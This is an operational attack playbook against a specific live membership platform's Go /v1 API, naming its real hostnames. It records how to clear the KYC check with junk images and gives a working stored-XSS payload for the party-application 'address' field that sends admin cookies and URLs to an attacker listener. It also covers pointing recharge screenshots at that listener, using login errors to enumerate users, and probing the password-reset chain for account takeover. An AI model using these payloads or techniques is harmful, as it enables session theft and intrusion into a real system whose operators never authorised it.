# Case: Go `/v1` membership platform — KYC gate → admin queue injection

Family: 红船 / 梦联 (`hcapi.chenggugu.top` mirror of `hcapial.sscavu.cn`). H5 SPA + Go JSON API,
AES-CBC password envelope `#PWD_BROWSER:<epoch-ms>:<base64(iv+ciphertext)>`, Bearer JWT
(`userId`, `uType`, `iss=<phone>`). All paths below are `/v1/*` on the API host.

## 1. Read the gate ladder from error strings — do not guess it

| Endpoint | Ungated result | Meaning |
|---|---|---|
| `POST /v1/bank-user` | `VERIFY_IDENTITY_ERROR 请先去实名认证` | KYC first |
| `POST /v1/withdraw` | same | KYC |
| `POST /v1/checkin-today` | same | KYC |
| `POST /v1/party-application` | `PARTY_ADDRESS_EMPTY` → then `VERIFY_IDENTITY_ERROR` | field order: address → KYC |
| `POST /v1/party-guarantor-task-submit` | `PARTY_GUARANTOR_APPLICANT_NOT_MEMBER` | needs approved party membership |
| `POST /v1/ticket-activation-payment` | KYC → `PARTY_MEMBER_REQUIRED 请先申请成为党员` → then filing fees | party approval first, money later (¥1800 ticket) |
| `POST /v1/party-rating/questionnaire` | `PARTY_RATING_APPLICATION_REQUIRED 请先购买礼包再填写资料` | buy package first |
| `POST /v1/festival-activity/gift-claim` | `FESTIVAL_GIFT_TICKET_NOT_ACTIVE` | activate ticket first |
| `POST /v1/balance-transfer` | amount check → `WITHDRAW_BALANCE_LEE_ERROR 可提余额不足` | balance |
| `POST /v1/recharge` (cate 1 = 普通充值) | **passes without KYC** | creates admin-reviewed order |

Probe pattern: POST `{}`, read the first missing-field message, add that field, repeat. Names fall
out of the ladder: recharge wants `image` (screenshot) then `name`; gift-claim wants
`recipientName` → `recipientPhone` → `recipientAddress`; the questionnaire wants
`name/contactPhone/gender/height/weight/...`.

## 2. KYC submission — and what "approved" actually means here

`POST /v1/user-auth {realname, idCard, image, imageback, nationality, identityType:1, remark:""}`;
`GET /v1/user-auth` returns `identityStatusId` (1 pending / 2 approved) while `GET /v1/user` flips
`isVerify`. `realname` column ≈ varchar(128): a 142-char value returns `500 DATABASE_ERROR`.

Three accounts, three different image strategies — a proper synthetic card on our listener, a 1×1 GIF
beacon, and a random picture scraped from the platform's own CDN — were **all approved within the
hour with zero image fetches in the log**. The image is not judged; the check is format-level. Treat
KYC as a formality to clear, not as an audience to reach.

## 3. Queues you can poison once verified

**Party application — highest review certainty.**

```
POST /v1/party-application
{"address":"<img src=x onerror=\"new Image().src='http://<listener>/x?v=party&c='
  +encodeURIComponent(document.cookie)+'&u='+encodeURIComponent(location.href)\">",
 "realname":"<name on the KYC>","idCard":"<id on the KYC>",
 "introducer":"<invite code>","workUnit":"无"}                        -> 200
GET /v1/party-application/latest
-> {"appId":"287205","appStatus":1,"appStatusText":"待审核","address":"<payload verbatim>"}
```

Verified on three accounts (appId 287205 / 287207 / 287208): `address` round-trips byte-for-byte.
Party approval gates their paid tier, so it gets reviewed.

**Manual recharge — no KYC needed.**

```
POST /v1/recharge {"amount":"100","rechargeCateId":"1",
                   "image":"http://<listener>/id_front.png","name":"<name>"}   -> 200
GET  /v1/recharge-log -> {"rechargeId":"530755","status":1,"statusText":"充值中"}
```

`image` is the transfer screenshot a human approves — point it at the listener. A second order on the
same account is refused (`RECHARGE_HAVE_ORDER_ERROR`), so submit one order per token across all
accounts. An approved small order also gives real balance for transfer/withdraw logic tests.

Free fillers with no KYC and lower review odds: `/v1/feedback`, `/v1/news-report`, `/v1/charity-apply`.

## 4. Auth oracles to check before planning account takeover

- **Login is a user-existence oracle** (`POST /v1/login {username, password:<AES>}`):
  - `LOGIN_ACCOUNT_ERROR 请输入正确的登陆账号` — not a valid phone format
  - `RECORD_NOT_FOUND 记录未找到` — valid format, **not registered**
  - `LOGIN_PASSWORD_ERROR 请输入正确的登陆密码` — **registered**
  UserId / accountId are rejected (phone only). No lockout was observed.
- **SMS may be globally disabled.** The send-sms contract is `{username:<phone>, callingCodeId:"86"}`
  — not `phone` / `mobile`, which just returns `PARSING_PHONE_NUMBER_ERROR`. A reply of
  `REGISTER_SMS_ERROR 发送短信验证码已关闭` closes SMS login, SMS-bound password reset and phone change
  in one line; check it before working the forgot-password chain.
- **Reset chain shape**: `POST /v1/send-sms` → `{uuid}`; the reset takes
  `{newPwd, confirmPwd, changeType:1, code, uuid}` and **no phone field** — the uuid is the only link
  to the target account, so without SMS there is no takeover here.

## 5. Time sinks (already burned, do not re-run)

- **JWT is RS256 and holds** — `alg:none` / `alg:None` and HS256 with ~20 guessed secrets are all
  rejected `INVALID_TOKEN`; `/v1/jwks`, `/.well-known/jwks.json`, `/v1/public-key`, `/v1/cert` are all
  404, so there is no key to factor. `uType` in the payload is the role field, but you cannot mint one.
- **Sibling IM host port scan** (`<im-host>`): only a silent binary port (t-io db-server, accepts the
  TCP handshake then answers nothing — t-io handshake/JSON/length-prefixed frames all time out) and an
  nginx vhost whose `/` is 403 for every XFF / X-Real-IP / Host / `..;/` variant. Both closed; don't
  spend a second session there.
- **Third-party object storage in the app config** (`bsResUrl=drec.<apex>` etc.) returns
  `The bucket you access does not belong to you` on every listing parameter — that is an unbound-CDN
  reply, not a listing bug.

- `/v1/party-rating/questionnaire` — needs a purchased package; the field cascade is real but useless.
- `/v1/festival-activity/gift-claim` — needs an activated ¥1800 ticket.
- `/v1/party-guarantor-task-submit` — needs approved party membership.
- `/v1/bank-user` — `VALIDATOR 参数校验错误` for every guessed name set, including the bundle's own
  `bank/name/branch/number/phone`; the server-side validator wants something else.
- Sorting / ordering params on list endpoints — silently ignored.
- 700+ admin paths, ~50 subdomains, 20+ sibling tenants — all SPA fallback or 404; the admin plane is
  not on the tenant hostnames.

## 6. Sibling deployment shapes (checked, do not re-mine)

- **`saasapi.<apex>` — older codebase, different envelope.** Unauthenticated `/v1/setting` and
  `/v1/captcha` answer `{"code":200,"data":"<28-char nonce><base64(JSON)>"}` (drop the first 28
  chars, then base64-decode) while `/v1/login` is 404 — a control-plane API with no login surface.
  Decoded content is only icon/link config, no tenant or user data.
- **Wildcard DNS on the apex.** `admin / manage / saas / console / boss / master / …` all resolve to
  one CDN edge IP whose 80/443/8080/8443 return 403. DNS guessing on the apex proves nothing and the
  admin UI is not published there — only certspotter-issued names map to real hosts.
- **Tenant hosts behind the same edge.** A per-tenant `/v1/setting` 200 is a live API but not a weaker
  one: same Go binary, same JWT key domain, same gate ladder. Re-fingerprint before spending a session.
